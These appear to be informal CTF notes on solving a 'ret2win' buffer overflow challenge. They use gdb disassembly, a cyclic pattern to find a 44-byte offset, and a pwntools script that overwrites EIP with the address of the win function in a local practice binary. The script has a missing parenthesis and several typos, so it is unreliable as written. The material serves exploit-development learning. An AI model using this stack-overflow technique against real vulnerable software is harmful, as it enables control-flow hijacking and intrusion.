- define the function will be returned to 

```c
info functions //locate teh functions 

disas ret2win
// i prefere to use ghydara to understand the functiosns 
//0x0804862c
```
- create a pattern `cyclic 100` to get the offset
- define the EIP value with `cyclic -l PATT` = 44 as OFFSITE
- make a payload with this pattern 
```python
from pwn import *

p = process('./ret2win')
payload = b"A"*44 +p32(0x0804862c) #p64 for 64-bit

p.sendlineafter(b'read()!', payload

print(p.recvall().decode()) # jusr delete decode() id it didnt work
 ```